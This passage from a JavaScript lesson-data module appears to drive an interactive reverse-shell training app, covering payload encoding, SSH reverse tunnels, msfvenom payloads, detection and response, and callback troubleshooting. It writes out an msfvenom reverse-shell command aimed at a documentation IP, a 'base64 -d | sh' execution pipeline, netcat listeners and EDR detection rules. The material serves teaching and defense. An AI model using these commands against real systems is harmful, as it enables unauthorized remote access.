    'A payload crosses several parsers before it executes. Separate shell quoting from transport encoding, then follow base64 and PowerShell EncodedCommand through the layers without treating encoding as encryption.',
  nodes: ['target', 'operator', 'egress', 'target.service', 'target.shell', 'defender'],
  stores: ['operator', 'egress', 'target', 'defender'],
  nodeLabels: LABELS,
  steps: [
    {
      from: 'operator', to: 'operator', badge: 'count the quoting layers', channel: 'internal',
      detail:
        'A command may cross a web form, a shell, a database, a JSON parser and the target shell. Each layer has its own quoting rules. A payload that works in one context can fail in another because a quote, space or `$` was consumed earlier.\n\nWrite the payload for the final interpreter, then encode for the transport. Do not mix the two problems.',
      http: {
        req: 'HTTP body -> JSON -> web framework -> /bin/sh -> payload',
        res: 'each parser consumes or preserves different characters',
      },
      tags: ['quoting', 'parsers', 'JSON', 'shell'],
    },
    {
      from: 'operator', to: 'operator', badge: 'base64 as a transport encoding', channel: 'cli',
      detail:
        'Base64 maps arbitrary bytes to a text alphabet. It is not encryption and provides no confidentiality. Its value is transporting a command through a channel that mangles quotes or special characters.\n\nUse `base64 -w0` on Linux or `[Convert]::ToBase64String` on PowerShell. Decode at the target with `base64 -d` and execute only in an authorized lab.',
      http: {
        req: '$ printf %s "id; uname -a" | base64 -w0',
        res: 'aWQ7IHVuYW1lIC1h',
      },
      vault: [
        add('operator', ITEM.payload({ id: 'b64', name: 'Base64 payload', meta: 'transport encoding · not encryption', value: 'aWQ7IHVuYW1lIC1h' })),
      ],
      tags: ['base64', 'transport', 'not encryption', 'mangling'],
    },
    {
      from: 'operator', to: 'target.service', badge: 'deliver the encoded string', channel: 'network',
      detail:
        'The encoded string travels through the vulnerable input path. The target decodes it and passes the result to a shell. If the transport changes the string, decode fails before any command runs.\n\nThis is a common failure point: URL encoding, plus signs, line wrapping or a length limit can corrupt base64. Verify the exact bytes the target receives.',
      http: {
        req: 'POST /api/export\n\n{"format":"csv","note":"aWQ7IHVuYW1lIC1h"}',
        res: 'target receives the string\nbase64 -d succeeds',
      },
      tags: ['delivery', 'URL encoding', 'length limits', 'corruption'],
    },
    {
      from: 'target.service', to: 'target.shell', badge: 'decode and execute', channel: 'internal',
      detail:
        'The target decodes the string and executes the result in the shell context. The decoded command is exactly what the shell sees; any quoting added by the decoder becomes part of the command.\n\nFor a reverse shell, the decoded payload still needs the correct callback address, port and descriptor redirection.',
      http: {
        req: 'echo aWQ7IHVuYW1lIC1h | base64 -d | sh',
        res: 'uid=33(www-data)\nLinux app 6.1.0',
      },
      tags: ['decode', 'execute', 'callback'],
    },
    {
      from: 'target.shell', to: 'operator', badge: 'PowerShell -EncodedCommand is UTF-16LE', channel: 'back',
      detail:
        'PowerShell’s `-EncodedCommand` expects UTF-16LE bytes encoded as base64. A UTF-8 base64 string is a different encoding and fails or decodes to garbage.\n\nThe payload still needs correct PowerShell quoting. Encoding solves transport, not syntax. On Linux, `iconv -f UTF-8 -t UTF-16LE | base64 -w0` produces the right shape.',
      http: {
        req: 'powershell -NoProfile -EncodedCommand SQBFAFgA...',
        res: 'UTF-16LE decoded\ncommand executed in the target PowerShell',
      },
      vault: [
        add('operator', ITEM.payload({ id: 'ps', name: 'PowerShell EncodedCommand', meta: 'UTF-16LE · base64', value: 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...' })),
      ],
      tags: ['PowerShell', 'EncodedCommand', 'UTF-16LE', 'iconv'],
    },
    {
      from: 'target.service', to: 'target.shell', badge: 'URL and double-URL encoding', channel: 'internal',
      detail:
        'URL encoding protects characters that a web parser would otherwise interpret. Double encoding is sometimes needed when a framework decodes once before the payload reaches the shell. Each extra layer must be decoded exactly once.\n\nCount the decoders. A payload that is decoded twice but encoded once will not match.',
      http: {
        req: '%2569%2564%253B%2520%2575%256E%2561%256D%2565',
        res: 'decoded once by the framework\ndecoded again by the target wrapper',
      },
      tags: ['URL encoding', 'double encoding', 'decoder count'],
    },
    {
      from: 'target.shell', to: 'defender', badge: 'encoded commands are visible in telemetry', channel: 'report',
      detail:
        'Encoded commands are not invisible. Process creation logs show the full command line, including `-EncodedCommand`, `base64 -d`, long opaque strings and unusual parent-child relationships. EDR can decode common encodings.\n\nDetection should focus on the behaviour and parentage, not only on the string. A legitimate deployment tool can also use base64.',
      vault: [
        add('defender', ITEM.evidence({ id: 'cmdline', name: 'Encoded command line', meta: 'process · parent · base64', value: 'pid 4311 ppid 4102 user www-data\n/bin/sh -c echo aWQ7... | base64 -d | sh\npowershell -EncodedCommand ...' })),
      ],
      tags: ['telemetry', 'command line', 'EDR', 'detection'],
    },
    {
      from: 'operator', to: 'operator', badge: 'test in the lab, not in production', channel: 'cli',
      detail:
        'Encoding behavior depends on the exact parser versions on the target. Test with the same shell, PowerShell version and framework in an isolated lab. Record the encoded string and the decoded command.\n\nNever treat encoding as evasion. It is a compatibility tool. Authorization and scope still control whether the test is legitimate.',
      tags: ['lab test', 'version', 'authorization', 'compatibility'],
    },
  ],
  notes: [
    'Encoding is not encryption. Base64 is reversible by anyone.',
    'PowerShell -EncodedCommand uses UTF-16LE, not UTF-8.',
    'Count every decoder between your input and the final shell.',
    'Process command lines and parentage remain visible even when the payload is encoded.',
  ],
  config: [
    cfg('Encoding checklist', [
      'Identify the final interpreter and its quoting rules.',
      'Choose the transport encoding: none, URL, base64 or UTF-16LE base64.',
      'Decode exactly as many times as the transport encodes.',
      'Verify the exact bytes on the target; do not assume the framework preserved them.',
      'Record the encoded and decoded forms in the lab notes.',
    ]),
  ],
  pitfalls: [
    'Using UTF-8 base64 for PowerShell -EncodedCommand.',
    'Double-decoding a single-encoded string.',
    'Assuming base64 hides the command from logs or EDR.',
    'Testing only in a local shell and not through the actual transport.',
  ],
  productionChecks: [
    'Command-line telemetry captures encoded and decoded process arguments.',
    'EDR rules correlate encoding with unusual parent processes.',
    'Application input validation blocks command separators at the source.',
    'Encoding behavior is tested against the exact target versions.',
  ],
};

export const revshellSshTunnel = {
  id: 'revshell-ssh-tunnel',
  title: 'SSH reverse tunnel — a port forward is not a shell',
  topic: 'revshell',
  layout: 'ssh',
  category: 'revshell-tunnels',
  level: 'advanced',
  minutes: 14,
  tags: ['ssh -R', 'reverse tunnel', 'GatewayPorts', 'PermitOpen', 'forced command', 'remote forward', 'NAT'],
  summary:
    'Compare a reverse shell with an SSH remote forward. The target initiates SSH to a relay, the relay listens on a port and forwards connections back to a service on the target. No shell is created unless the key or service allows one.',
  nodes: ['client', 'bastion', 'service', 'remoteuser', 'monitor'],
  stores: ['local', 'sshnet', 'bastion', 'sshaudit'],
  nodeLabels: {
    client: { name: 'Target host', sub: 'behind NAT · ssh client' },
    bastion: { name: 'Public relay', sub: 'sshd · remote forward' },
    service: { name: 'Local service', sub: '127.0.0.1:8080 · app' },
    remoteuser: { name: 'Remote user', sub: 'internet · relay client' },
    monitor: { name: 'Relay audit', sub: 'forward · source · bytes' },
  },
  steps: [
    {
      from: 'client', to: 'client', badge: 'target opens ssh -R to the relay', channel: 'cli',
      detail:
        'The target initiates an outbound SSH connection to the relay. No inbound port is opened on the target. The session carries a request to listen on a relay port and forward connections to a local service.\n\nThis is the same direction advantage as a reverse shell, but the protocol is SSH and the target must run an SSH client with a valid credential.',
      http: {
        req: '$ ssh -N -R 8080:127.0.0.1:8080 tunnel@relay.example.com',
        res: 'outbound SSH to relay:22\nremote forward request: 127.0.0.1:8080',
      },
      vault: [
        add('local', ITEM.sshconfig({ id: 'tunnelcfg', name: 'Tunnel client config', meta: 'relay · remote forward', value: 'Host relay-tunnel\n  HostName relay.example.com\n  User tunnel\n  IdentityFile ~/.ssh/id_tunnel\n  ExitOnForwardFailure yes\n  ServerAliveInterval 30' })),
      ],
      tags: ['ssh -R', 'outbound', 'NAT', 'relay'],
    },
    {
      from: 'client', to: 'bastion', badge: 'transport + relay host key', channel: 'network',
      detail:
        'The client verifies the relay host key and authenticates with a dedicated key or certificate. The relay sees a normal SSH login from the target network.\n\nThe tunnel key should be restricted: a forced command, `permitopen`, `no-pty` and a source-address restriction where possible. A stolen tunnel key should not become an interactive shell.',
      http: {
        req: 'relay host key verified\npublickey tunnel\nno PTY requested',
        res: 'transport established\nsession has no shell',
      },
      vault: [
        add('bastion', ITEM.authorizedkeys({ id: 'tunnelkey', name: 'Tunnel authorized key', meta: 'restrict · no-pty · permitopen', value: 'restrict,no-pty,permitopen="127.0.0.1:8080" ssh-ed25519 AAAAC3Nza... tunnel@example.com' })),
      ],
      tags: ['host key', 'forced command', 'no-pty', 'permitopen'],
    },
    {
      from: 'bastion', to: 'client', badge: 'remote forward accepted', channel: 'back',
      detail:
        'The relay checks `AllowTcpForwarding`, `GatewayPorts` and `PermitOpen`. It then listens on the requested address and port and associates the listener with this SSH session.\n\nWith `GatewayPorts no`, the listener is loopback-only. `GatewayPorts clientspecified` lets the client request a public bind, which is an exposure decision.',
      http: {
        req: 'tcpip-forward 127.0.0.1:8080',
        res: 'forwarding permitted\nlistener created on relay',
      },
      vault: [
        add('bastion', ITEM.sshdconfig({ id: 'relaypolicy', name: 'Relay policy', meta: 'remote forward · loopback', value: 'AllowTcpForwarding remote\nGatewayPorts no\nPermitOpen 127.0.0.1:8080' })),
      ],
      tags: ['GatewayPorts', 'AllowTcpForwarding', 'PermitOpen'],
    },
    {
      from: 'remoteuser', to: 'bastion', badge: 'remote user reaches relay:8080', channel: 'network',
      detail:
        'A remote user or health check connects to the relay’s listener. If the listener is loopback-only, only processes on the relay can reach it. If it is public, anyone who can route to the relay can try.\n\nThe relay does not authenticate the remote user unless a fronting proxy or application does. The SSH tunnel only carries bytes.',
      http: {
        req: '$ curl http://relay.example.com:8080/health',
        res: 'HTTP/1.1 200 OK\nvia forwarded-tcpip channel',
      },
      tags: ['remote user', 'exposure', 'authentication'],
    },
    {
      from: 'bastion', to: 'client', badge: 'forwarded connection over the existing session', channel: 'back',
      detail:
        'The relay opens a `forwarded-tcpip` channel to the target over the existing SSH session. The target connects to its local service and relays the bytes back.\n\nNo new inbound connection reaches the target; the target’s original outbound session carries everything. This is the key operational difference from a bind shell.',
      http: {
        req: 'forwarded-tcpip 127.0.0.1:8080',
        res: 'target connects 127.0.0.1:8080\nbytes relayed over SSH',
      },
      vault: [
        add('sshnet', ITEM.forward({ id: 'fwd', name: 'Forwarded connection', meta: 'relay listener → target service', value: 'forwarded-tcpip\nrelay 127.0.0.1:8080 -> target 127.0.0.1:8080\nchannel encrypted' })),
      ],
      tags: ['forwarded-tcpip', 'no inbound', 'relay'],
    },
    {
      from: 'client', to: 'service', badge: 'target connects to its local service', channel: 'network',
      detail:
        'The target connects to `127.0.0.1:8080` — its own local service. The service is not exposed directly; it is reachable only through the tunnel, subject to the relay listener’s exposure and any application authentication.\n\nIf the service is a shell or an unauthenticated admin panel, the tunnel has effectively published it. The tunnel itself is not an authentication layer.',
      http: {
        req: 'GET /health HTTP/1.1',
        res: '200 OK\nservice: internal-app',
      },
      tags: ['local service', 'authentication', 'exposure'],
    },
    {
      from: 'bastion', to: 'monitor', badge: 'relay logs and byte counts', channel: 'report',
      detail:
        'The relay logs the login, the remote-forward request, the bind address and the connection count. Correlate it with the target’s outbound SSH session.\n\nA long-lived reverse tunnel is a persistent path. Alert on new tunnel users, unexpected bind addresses and long sessions.',
      vault: [
        add('sshaudit', ITEM.evidence({ id: 'audit', name: 'Reverse-tunnel audit', meta: 'login · forward · bytes', value: '2026-12-03T10:02Z tunnel accepted publickey\nremote forward 127.0.0.1:8080\nconnections 42 · bytes 1.2 MB' })),
      ],
      tags: ['audit', 'persistence', 'alerting'],
    },
    {
      from: 'client', to: 'bastion', badge: 'revoke the tunnel key and close the forward', channel: 'back',
      detail:
        'Removing the authorized key or certificate stops future tunnels; closing the session removes the current listener. Verify both. A closed session without revocation leaves the credential usable.\n\nCompare with a reverse shell: the tunnel is a TCP path, not a command interpreter. It becomes a shell only if the forwarded service is a shell or the SSH key allows a shell.',
      tags: ['revocation', 'cleanup', 'tunnel vs shell'],
    },
  ],
  notes: [
    'ssh -R forwards a TCP port; it does not create a shell by itself.',
    'The target initiates the SSH connection, so no inbound port is needed on the target.',
    'GatewayPorts and PermitOpen decide the relay bind and destination policy.',
    'A tunnel key is a remote-access credential; restrict it and revoke it when the service retires.',
  ],
  config: [
    cfg('Target side', [
      '`ssh -N -R 8080:127.0.0.1:8080 tunnel@relay` with a dedicated key or certificate.',
      '`ExitOnForwardFailure=yes` so a rejected forward is visible.',
      '`ServerAliveInterval=30` and a supervisor for reconnect.',
      'No PTY and no shell request (`-N`) unless the use case requires them.',
    ]),
    cfg('Relay side', [
      '`AllowTcpForwarding remote`, `GatewayPorts no`, `PermitOpen 127.0.0.1:8080`.',
      'Restrict the tunnel key with `restrict,no-pty,permitopen=...` in authorized_keys.',
      'Log remote-forward requests and connection counts.',
      'Revoke the key/certificate when the tunnel is retired.',
    ]),
  ],
  pitfalls: [
    'Calling an SSH tunnel a shell. The forwarded service decides what is reachable.',
    'Setting GatewayPorts clientspecified without an exposure review.',
    'Using an unrestricted key that can also open an interactive shell.',
    'Leaving the tunnel key valid after the service is retired.',
  ],
  productionChecks: [
    'Tunnel keys are dedicated, restricted and short-lived.',
    'Relay bind and destination policy are explicit and tested.',
    'Remote-forward requests and byte counts are logged.',
    'Retirement includes key revocation and listener verification.',
  ],
};

export const revshellFrameworks = {
  id: 'revshell-frameworks',
  title: 'Framework payloads — staging, handlers and what MSFVenom really builds',
  topic: 'revshell',
  layout: 'revshell',
  category: 'revshell-tunnels',
  level: 'advanced',
  minutes: 14,
  tags: ['MSFVenom', 'staged', 'stageless', 'shellcode', 'handler', 'payload', 'meterpreter', 'framework'],
  summary:
    'A framework payload is still code running as the target user. Compare staged and stageless payloads, see what a handler does, and separate payload format from exploitability, privilege and detection.',
  nodes: ['target', 'operator', 'target.service', 'target.shell', 'egress', 'defender'],
  stores: ['operator', 'target', 'egress', 'defender'],
  nodeLabels: LABELS,
  steps: [
    {
      from: 'operator', to: 'operator', badge: 'choose the payload contract', channel: 'cli',
      detail:
        'A framework payload is described by platform, architecture, transport and stage. A Linux x86-64 reverse TCP payload is not the same artifact as a PowerShell one; the handler and the target runtime must match.\n\nThe framework does not create a vulnerability. It packages the code that runs after an execution primitive already exists.',
      http: {
        req: '$ msfvenom -p linux/x64/shell_reverse_tcp LHOST=198.51.100.20 LPORT=4443 -f elf -o lab-payload',
        res: 'Payload size: 74 bytes\nFinal size of elf file: 250 bytes\nlab-payload written (lab only)',
      },
      tags: ['MSFVenom', 'payload', 'platform', 'architecture'],
    },
    {
      from: 'operator', to: 'target.service', badge: 'deliver the artifact through the entry point', channel: 'network',
      detail:
        'The artifact has to reach the target through an existing execution primitive or upload path. Delivery is separate from payload generation, and it is usually the part that security controls observe first.\n\nA file upload, a command injection, a scheduled task or a signed installer are different delivery problems with different evidence.',
      http: {
        req: 'upload or execute the lab artifact\n(no real artifact exists in this simulation)',
        res: 'entry point reached\npayload starts in the service context',
      },
      tags: ['delivery', 'execution primitive', 'upload'],
    },
    {
      from: 'target.service', to: 'target.shell', badge: 'stageless payload runs immediately', channel: 'internal',
      detail:
        'A stageless payload contains the full implementation in one artifact. It is larger but needs no second network stage. A staged payload sends a small stager that downloads or maps the larger stage.\n\nStaging adds a second network event and more failure points. Stageless is simpler to reason about; staged can be smaller on the initial path.',
      http: {
        req: 'stageless: full payload in one file\nstaged: stager -> download stage',
        res: 'process created\ncallback starts',
      },
      tags: ['stageless', 'staged', 'stager', 'size'],
    },
    {
      from: 'target.shell', to: 'egress', badge: 'callback to the handler', channel: 'network',
      detail:
        'The payload connects to the handler address and port. The handler is the framework-side listener that speaks the payload protocol, not just a raw TCP socket.\n\nThe same egress rules apply. A handler on a public host is an exposed service; a handler behind NAT needs a reachable path.',
      http: {
        req: 'connect 198.51.100.20:4443',
        res: 'handler accepts\nsession established',
      },
      tags: ['handler', 'listener', 'egress', 'callback'],
    },
    {
      from: 'operator', to: 'target.shell', badge: 'handler and session type', channel: 'back',
      detail:
        'A plain shell handler gives a command shell. A Meterpreter or equivalent session is a framework-specific agent with its own command set and transport behavior. Both run with the target user’s privileges.\n\nSession type is not privilege. A Meterpreter session as `www-data` is still `www-data`; local privilege escalation is a separate problem.',
      http: {
        req: 'handler started\nsession opened: shell',
        res: 'uid=33(www-data)\nframework session active',
      },
      tags: ['handler', 'Meterpreter', 'session', 'privilege'],
    },
    {
      from: 'operator', to: 'operator', badge: 'encoders do not make a payload invisible', channel: 'cli',
      detail:
        'Encoders transform bytes for compatibility, not for guaranteed evasion. Modern EDR and antivirus use behavior, memory and reputation signals, not only byte signatures. A “encoded” payload can be more suspicious, not less.\n\nUse encoding only to satisfy a transport constraint, and never treat a framework’s encoder as an authorization or safety control.',
      http: {
        req: '-e x64/xor -i 3   # compatibility/transformation, not a guarantee',
        res: 'payload still executes as the target user\nbehavior remains observable',
      },
      tags: ['encoder', 'evasion', 'EDR', 'signature'],
    },
    {
      from: 'target.shell', to: 'defender', badge: 'framework artifacts and behavior', channel: 'report',
      detail:
        'Defenders see process ancestry, command lines, file writes, network flows and memory behavior. A framework payload may leave recognizable strings or module loads, but absence of a signature is not proof of safety.\n\nCorrelate the initial access vector with the payload execution and the callback. The framework name is less important than the behavior chain.',
      vault: [
        add('defender', ITEM.evidence({ id: 'behavior', name: 'Payload behavior chain', meta: 'entry · process · network', value: 'web worker -> unexpected child\noutbound tcp/4443\nfile write in /tmp\nsession established' })),
      ],
      tags: ['behavior', 'artifacts', 'correlation', 'EDR'],
    },
    {
      from: 'defender', to: 'operator', badge: 'scope, authorization and cleanup', channel: 'report',
      detail:
        'A framework makes payload generation easy, which makes scope discipline more important. Record the authorized target, time window, payload hash, handler and cleanup. Never test against a system you do not own or have written permission to test.\n\nAfter the exercise, remove artifacts, stop handlers, revoke credentials and document the detection gaps found.',
      tags: ['authorization', 'scope', 'cleanup', 'reporting'],
    },
  ],
  notes: [
    'A payload is code, not an exploit. It needs an execution primitive and a compatible runtime.',
    'Staged payloads add a second network stage and more failure points.',
    'Session type does not change privilege; the target account does.',
    'Encoders transform bytes for compatibility; they are not a reliable evasion control.',
  ],
  config: [
    cfg('Lab framework checklist', [
      'Authorized target, time window and scope documented before generating anything.',
      'Payload platform/architecture/transport matches the target and handler.',
      'Handler address and port are reachable in the isolated lab.',
      'Record payload hash and artifacts for cleanup and detection validation.',
      'Stop handlers, remove artifacts and revoke credentials after the exercise.',
    ]),
  ],
  pitfalls: [
    'Treating a framework session as automatically privileged.',
    'Assuming an encoder guarantees evasion.',
    'Forgetting that staged payloads require a second network path.',
    'Running a framework against an out-of-scope host.',
  ],
  productionChecks: [
    'Egress filtering blocks unapproved handler destinations.',
    'EDR and auditd correlate entry vector, payload process and callback.',
    'Service accounts cannot write executable files to served directories.',
    'Exercise scope, authorization and cleanup are documented.',
  ],
};

export const revshellDetectRespond = {
  id: 'revshell-detect-respond',
  title: 'Detect and respond — process tree, flow and evidence',
  topic: 'revshell',
  layout: 'revshell',
  category: 'revshell-defense',
  level: 'advanced',
  minutes: 14,
  tags: ['detection', 'EDR', 'auditd', 'netflow', 'process tree', 'incident response', 'containment', 'evidence'],
  summary:
    'A web worker spawns a shell and opens an outbound flow. Follow the defender from the first alert through process, network and host evidence, containment and the control that prevents a repeat.',
  nodes: ['target', 'defender', 'target.service', 'target.shell', 'target.fd', 'egress', 'evidence'],
  stores: ['defender', 'target', 'egress', 'shellsession', 'evidence'],
  nodeLabels: LABELS,
  steps: [
    {
      from: 'defender', to: 'target.service', badge: 'alert: web worker spawned a shell', channel: 'report',
      detail:
        'The first high-fidelity signal is a process ancestry violation: a web service or application worker spawned `/bin/sh`, `bash`, `cmd.exe` or PowerShell. Legitimate deployments sometimes run scripts, so the rule needs a baseline.\n\nCapture the parent PID, child PID, user, command line and start time before the process disappears.',
      http: {
        req: 'EDR rule: process.parent.name in (nginx, httpd, node, java, php-fpm)\nand process.name in (sh, bash, dash, cmd.exe, powershell.exe)',
        res: 'alert: pid 4211 ppid 4102 user www-data\n/bin/sh -c ...',
      },
      vault: [
        add('defender', ITEM.process({ id: 'alertproc', name: 'Suspicious process', meta: 'web worker → shell', value: 'pid 4211 ppid 4102 user www-data\n/bin/sh -c ...\nstart 09:14:02Z' })),
      ],
      tags: ['process ancestry', 'EDR', 'web worker', 'shell'],
    },
    {
      from: 'target.service', to: 'target.shell', badge: 'inspect parentage and command line', channel: 'internal',
      detail:
        'Confirm the parent is the service, not an administrator or a deployment tool. Read the full command line, working directory, environment and start time. A shell from a web worker is different from a shell from a cron job with a documented script.\n\nDo not kill the process yet if you still need volatile evidence.',
      tags: ['parentage', 'command line', 'baseline', 'volatile evidence'],
    },
    {
      from: 'target.shell', to: 'target.fd', badge: 'map descriptors and sockets', channel: 'report',
      detail:
        'Read `/proc/<pid>/fd` to see what the shell has open. A socket on fd 0, 1 and 2 is a strong reverse-shell signature. A PTY on fd 3 or higher suggests an interactive upgrade.\n\nCorrelate the socket inode with `ss -tnp` or the kernel connection table to get the peer address and port.',
      http: {
        req: '# ls -l /proc/4211/fd\n# ss -tnp | grep 4211',
        res: '0 -> socket:[40211]\n1 -> socket:[40211]\n2 -> socket:[40211]\nESTAB 198.51.100.23:51544 -> 198.51.100.20:4443',
      },
      vault: [
        add('target', ITEM.fd({ id: 'fdev', name: 'Socket descriptors', meta: '0/1/2 → same socket', value: '0 -> socket:[40211]\n1 -> socket:[40211]\n2 -> socket:[40211]\npeer 198.51.100.20:4443' })),
        add('target', ITEM.netconn({ id: 'conn', name: 'Established flow', meta: 'target → listener', value: '198.51.100.23:51544 -> 198.51.100.20:4443 ESTABLISHED\ntcp · bytes_out 18432 · bytes_in 2201' })),
      ],
      tags: ['/proc', 'ss -tnp', 'socket inode', 'flow'],
    },
    {
      from: 'target.fd', to: 'egress', badge: 'confirm the outbound flow and NAT', channel: 'report',
      detail:
        'Confirm the flow through the firewall or flow log. The target’s private address may be translated; the listener sees the public address. Correlate timestamps and ports.\n\nA flow record alone is not proof of a shell, but it ties the process to the network destination.',
      vault: [
        add('egress', ITEM.netconn({ id: 'flowlog', name: 'Flow record', meta: 'NAT · 09:14:03Z', value: '2026-12-03T09:14:03Z\n10.20.30.15:51544 -> 198.51.100.20:4443\nNAT 198.51.100.23:51544\nbytes 18432/2201' })),
      ],
      tags: ['flow log', 'NAT', 'timestamp', 'correlation'],
    },
    {
      from: 'defender', to: 'evidence', badge: 'preserve volatile state', channel: 'report',
      detail:
        'Preserve the process list, `/proc` data, socket table, logs, shell history, scheduled tasks and any files the process wrote. Capture memory if policy and tooling allow. Record who collected what and when.\n\nOrder matters: volatile data disappears when the process exits or the host reboots. Preserve first, then contain.',
      vault: [
        add('evidence', ITEM.evidence({ id: 'volatile', name: 'Volatile evidence', meta: 'process · sockets · /proc', value: 'process table snapshot\n/proc/4211/fd\nss -tnp output\nauditd EXECVE record\nno memory image (policy)' })),
      ],
      tags: ['forensics', 'volatile data', 'chain of custody'],
    },
    {
      from: 'defender', to: 'target.service', badge: 'contain the host and block the flow', channel: 'report',
      detail:
        'Contain the host at the network layer, block the destination, and isolate the service. Do not only kill the shell: the vulnerable service can spawn another one.\n\nContainment must not destroy evidence. Coordinate with the incident lead and document every action.',
      vault: [
        add('defender', ITEM.firewall({ id: 'contain', name: 'Containment rule', meta: 'block listener · isolate host', value: 'deny target -> 198.51.100.20:4443\nisolate host from production\npreserve management access' })),
      ],
      tags: ['containment', 'isolation', 'block destination'],
    },
    {
      from: 'defender', to: 'target.shell', badge: 'remove the execution path and persistence', channel: 'report',
      detail:
        'Fix the injection, upload or execution path. Remove any persistence, scheduled tasks, modified files and credentials. Rotate credentials that the shell could read.\n\nA clean process list is not a clean host. Verify the fix with a repeat test in a controlled environment.',
      tags: ['root cause', 'persistence', 'credential rotation', 'verification'],
    },
    {
      from: 'defender', to: 'evidence', badge: 'close the loop with detection coverage', channel: 'report',
      detail:
        'Write the timeline, the detection gaps and the controls added. Map the behavior to a framework such as MITRE ATT&CK, but do not stop at a label: test that the new rule catches the behavior and does not flood on legitimate scripts.\n\nThe next attempt should be detected earlier and contained faster.',
      vault: [
        add('evidence', ITEM.evidence({ id: 'report', name: 'Post-incident report', meta: 'timeline · gaps · actions', value: 'detection: process ancestry + egress\ngap: no alert on PTY allocation\naction: tighten egress allow-list\nreview: 30 days' })),
      ],
      tags: ['MITRE ATT&CK', 'detection engineering', 'post-incident', 'review'],
    },
  ],
  notes: [
    'Correlate process ancestry, file descriptors and network flows; one signal alone is weak.',
    'Preserve volatile evidence before containment.',
    'Killing the shell does not remove the vulnerable execution path.',
    'Encoding and framework choice do not hide behavior from good telemetry.',
  ],
  config: [
    cfg('Defensive baseline', [
      'Service accounts: no interactive shell, no writable home, least privilege.',
      'Egress default-deny with explicit destinations and logging.',
      'auditd/EDR: process exec, network connect and file writes for service accounts.',
      'Alerts: web worker → shell, PTY allocation, new listening socket, uncommon egress.',
      'Incident response: volatile evidence first, then containment and credential rotation.',
    ]),
  ],
  pitfalls: [
    'Killing the shell before capturing the process and socket state.',
    'Blocking only the listener while the vulnerable service remains reachable.',
    'Treating an outbound connection as benign because it uses HTTPS or port 443.',
    'Closing the incident without rotating credentials the shell could read.',
  ],
  productionChecks: [
    'Detection rules are tested against both malicious and legitimate behavior.',
    'Egress logs are retained long enough to investigate.',
    'Service accounts cannot write executable content into served paths.',
    'Post-incident actions are tracked to completion and re-tested.',
  ],
};

export const revshellTroubleshoot = {
  id: 'revshell-troubleshoot',
  title: 'Troubleshooting a callback — listener, address, NAT, firewall, payload',
  topic: 'revshell',
  layout: 'revshell',
  category: 'revshell-defense',
  level: 'core',
  minutes: 12,
  tags: ['troubleshooting', 'callback', 'listener', 'NAT', 'firewall', 'tcpdump', 'payload', 'egress'],
  summary:
    'No callback? Work in order: is the listener running, is it bound to a reachable address, can the target route to it, does egress allow it, and does the payload actually execute and redirect descriptors?',
  nodes: ['target', 'operator', 'egress', 'target.service', 'target.shell', 'target.fd'],
  stores: ['operator', 'egress', 'target', 'shellsession'],
  nodeLabels: LABELS,
  steps: [
    {
      from: 'operator', to: 'operator', badge: 'verify the listener first', channel: 'cli',
      detail:
        'Check that the listener is running, bound to the intended address and still alive. `ss -ltnp` shows the real bind. A listener that exited or bound to `127.0.0.1` will never receive a remote callback.\n\nDo this before changing the payload. Most “payload failures” are listener or path failures.',
      http: {
        req: '$ ss -ltnp | grep 4443\n$ ps -fp $(pgrep -f "nc -l")',
        res: 'LISTEN 0 1 127.0.0.1:4443 0.0.0.0:* users:(("nc",pid=5120,fd=3))\nlistener bound to loopback only',
      },
      vault: [
        add('operator', ITEM.listener({ id: 'badbind', name: 'Loopback listener', meta: '127.0.0.1:4443 · unreachable remotely', value: 'nc -lvn 127.0.0.1 4443\nLISTEN 127.0.0.1:4443' })),
      ],
      tags: ['listener', 'ss -ltnp', 'loopback', 'bind'],
    },
    {
      from: 'operator', to: 'egress', badge: 'test the path from the target side', channel: 'network',
      detail:
        'From the target, test TCP reachability to the listener address and port. A timeout points at routing, NAT or egress policy. A refused connection points at a reachable host with no listener on that port.\n\nOnly test with authorization. The point is to separate path from payload before debugging code.',
      http: {
        req: '# from the target, lab only\n$ nc -vz -w 3 198.51.100.20 4443',
        res: 'Connection to 198.51.100.20 4443 port [tcp/*] succeeded!\n(path works)',
      },
      tags: ['path test', 'timeout', 'refused', 'egress'],
    },
    {
      from: 'egress', to: 'operator', badge: 'capture the SYN and the handshake', channel: 'report',
      detail:
        'If the path test is ambiguous, capture on the listener or the target. A SYN with no SYN-ACK means the listener or return path is missing. A completed handshake means the network is fine and the payload or shell is the problem.\n\nUse `tcpdump -nn -i any tcp port 4443` with a short capture window.',
      http: {
        req: '# tcpdump -nn -i any tcp port 4443',
        res: 'SYN 198.51.100.23.51544 > 198.51.100.20.4443\nSYN-ACK\nACK\nconnection established',
      },
      vault: [
        add('egress', ITEM.netconn({ id: 'pcap', name: 'Packet capture', meta: 'SYN / SYN-ACK / ACK', value: '09:50:01 SYN ->\n09:50:01 SYN-ACK <-\n09:50:01 ACK ->\nhandshake complete' })),
      ],
      tags: ['tcpdump', 'SYN', 'handshake', 'packet capture'],
    },
    {
      from: 'target.service', to: 'target.shell', badge: 'check the payload actually executed', channel: 'internal',
      detail:
        'If the network path works but no shell appears, check whether the payload process exists. A quoting error, missing binary or unsupported shell may have prevented execution entirely.\n\nRead the service error, the command line and the shell’s stderr. A payload that exits immediately leaves no listener-side trace.',
      http: {
        req: '# ps -ef | grep -E "bash|sh|nc|python"\n# read the service log for the last request',
        res: 'no child process\nservice log: /bin/sh: 1: Syntax error: ...',
      },
      tags: ['execution', 'quoting', 'missing binary', 'stderr'],
    },
    {
      from: 'target.shell', to: 'target.fd', badge: 'verify descriptor redirection', channel: 'internal',
      detail:
        'If the process exists and the TCP connection is established but the session is silent, inspect the descriptors. The shell may be connected to the service’s stdin/stdout instead of the socket.\n\nA reverse shell needs fd 0, 1 and 2 on the socket. A bind shell needs the accepted socket duplicated the same way.',
      http: {
        req: '# ls -l /proc/<pid>/fd',
        res: '0 -> pipe:[...]\n1 -> /dev/null\n2 -> pipe:[...]\nsocket not attached',
      },
      tags: ['file descriptors', 'redirection', 'silent shell'],
    },
    {
      from: 'operator', to: 'target.shell', badge: 'match transport and shell family', channel: 'back',
      detail:
        'Match the listener to the payload: UDP payload needs a UDP listener, TLS payload needs a TLS listener, IPv6 needs an IPv6 bind. A Bash payload needs Bash; `sh` on some systems is a minimal shell without `/dev/tcp`.\n\nDo not mix a TCP listener with a UDP payload and then debug the firewall.',
      tags: ['transport mismatch', 'Bash vs sh', 'UDP', 'TLS', 'IPv6'],
    },
    {
      from: 'operator', to: 'egress', badge: 'fix one layer and retest end to end', channel: 'network',
      detail:
